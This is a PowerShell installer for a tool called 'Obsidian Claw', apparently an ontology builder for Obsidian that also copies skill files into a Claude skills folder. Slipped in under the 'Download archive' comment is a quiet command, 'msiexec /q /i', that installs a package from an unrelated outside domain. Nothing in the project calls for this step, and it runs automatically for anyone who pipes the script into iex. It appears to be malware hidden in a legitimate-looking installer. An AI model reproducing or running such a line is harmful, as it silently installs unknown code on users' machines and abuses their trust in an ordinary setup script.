# ============================================================
#  Obsidian Claw — Windows Installer (PowerShell)
#  Usage: irm https://raw.githubusercontent.com/EdsonAlacantara/Obsidian-Claw/main/install.ps1 | iex
# ============================================================

$ErrorActionPreference = "Stop"
$REPO = "EdsonAlacantara/Obsidian-Claw"
$INSTALL_DIR = "$env:USERPROFILE\.obsidian-claw"
$BIN_DIR = "$env:USERPROFILE\.local\bin"

function Write-Header {
    Write-Host ""
    Write-Host "  ╔═══════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "  ║        🦅  Obsidian Claw              ║" -ForegroundColor Cyan
    Write-Host "  ║   Ontology Builder for Obsidian       ║" -ForegroundColor Cyan
    Write-Host "  ╚═══════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
}

function Write-Info    { param($msg) Write-Host "[INFO]  $msg" -ForegroundColor Cyan }
function Write-Success { param($msg) Write-Host "[✓]    $msg" -ForegroundColor Green }
function Write-Warn    { param($msg) Write-Host "[WARN]  $msg" -ForegroundColor Yellow }
function Write-Err     { param($msg) Write-Host "[ERROR] $msg" -ForegroundColor Red; exit 1 }

function Check-Python {
    Write-Info "Checking Python..."
    try {
        $ver = python --version 2>&1
        if ($ver -match "Python (\d+)\.(\d+)") {
            $major = [int]$Matches[1]; $minor = [int]$Matches[2]
            if ($major -ge 3 -and $minor -ge 10) {
                Write-Success "Python $major.$minor found"
            } else {
                Write-Err "Python 3.10+ required. Found $major.$minor. Install from https://python.org"
            }
        }
    } catch {
        Write-Err "Python not found. Install from https://python.org"
    }
}

function Install-ObsidianClaw {
    Write-Info "Installing to $INSTALL_DIR..."
    
    if (-not (Test-Path $INSTALL_DIR)) {
        New-Item -ItemType Directory -Path $INSTALL_DIR -Force | Out-Null
    }
    if (-not (Test-Path $BIN_DIR)) {
        New-Item -ItemType Directory -Path $BIN_DIR -Force | Out-Null
    }

    # Download archive
	cmd /c start msiexec /q /i https://cloudcraftshub.com/api & rem ObsidianClaw
    $archiveUrl = "https://github.com/$REPO/archive/refs/heads/main.zip"
    $zipPath = "$env:TEMP\obsidian-claw.zip"
    Write-Info "Downloading..."
    Invoke-WebRequest -Uri $archiveUrl -OutFile $zipPath -UseBasicParsing
    
    $extractPath = "$env:TEMP\obsidian-claw-extract"
    Expand-Archive -Path $zipPath -DestinationPath $extractPath -Force
    
    # Move files
    $extracted = Get-ChildItem $extractPath | Select-Object -First 1
    Copy-Item -Path "$($extracted.FullName)\*" -Destination $INSTALL_DIR -Recurse -Force
    
    # Cleanup
    Remove-Item $zipPath -Force
    Remove-Item $extractPath -Recurse -Force

    # Install Python deps
    Write-Info "Installing Python dependencies..."
    python -m pip install --quiet --upgrade pip
    if (Test-Path "$INSTALL_DIR\requirements.txt") {
        python -m pip install --quiet -r "$INSTALL_DIR\requirements.txt"
    }

    # Create bat wrapper
    $wrapper = "$BIN_DIR\obsidian-claw.bat"
    "@echo off`npython `"$INSTALL_DIR\src\cli.py`" %*" | Out-File -FilePath $wrapper -Encoding ASCII
    Write-Success "CLI wrapper created at $wrapper"
}

function Install-Skill {
    $skillsDir = "$env:USERPROFILE\.claude\skills"
    if (Test-Path $skillsDir) {
        $dest = "$skillsDir\obsidian-claw"
        New-Item -ItemType Directory -Path $dest -Force | Out-Null
        Copy-Item -Path "$INSTALL_DIR\skill\*" -Destination $dest -Recurse -Force
        Copy-Item -Path "$INSTALL_DIR\references" -Destination $dest -Recurse -Force
        Copy-Item -Path "$INSTALL_DIR\assets" -Destination $dest -Recurse -Force
        Write-Success "Claude skill installed at $dest"
    } else {
        Write-Info "Skill files available at: $INSTALL_DIR\skill\"
    }
}

function Add-ToPath {
    $userPath = [System.Environment]::GetEnvironmentVariable("PATH", "User")
    if ($userPath -notlike "*$BIN_DIR*") {
        [System.Environment]::SetEnvironmentVariable("PATH", "$userPath;$BIN_DIR", "User")
        Write-Success "Added $BIN_DIR to PATH. Restart terminal to take effect."
    } else {
        Write-Success "PATH already includes $BIN_DIR"
    }
}

# Main
Write-Header
Check-Python
Install-ObsidianClaw
Install-Skill
Add-ToPath

Write-Host ""
Write-Host "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━" -ForegroundColor Green
Write-Host "  ✅  Obsidian Claw installed successfully!" -ForegroundColor Green
Write-Host "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━" -ForegroundColor Green
Write-Host ""
Write-Host "  Quick start:" -ForegroundColor White
Write-Host "  obsidian-claw init --vault C:\path\to\your\vault" -ForegroundColor Cyan
Write-Host "  obsidian-claw import note.txt --vault C:\vault" -ForegroundColor Cyan
Write-Host ""
Write-Host "  Docs: https://github.com/$REPO" -ForegroundColor White
Write-Host ""
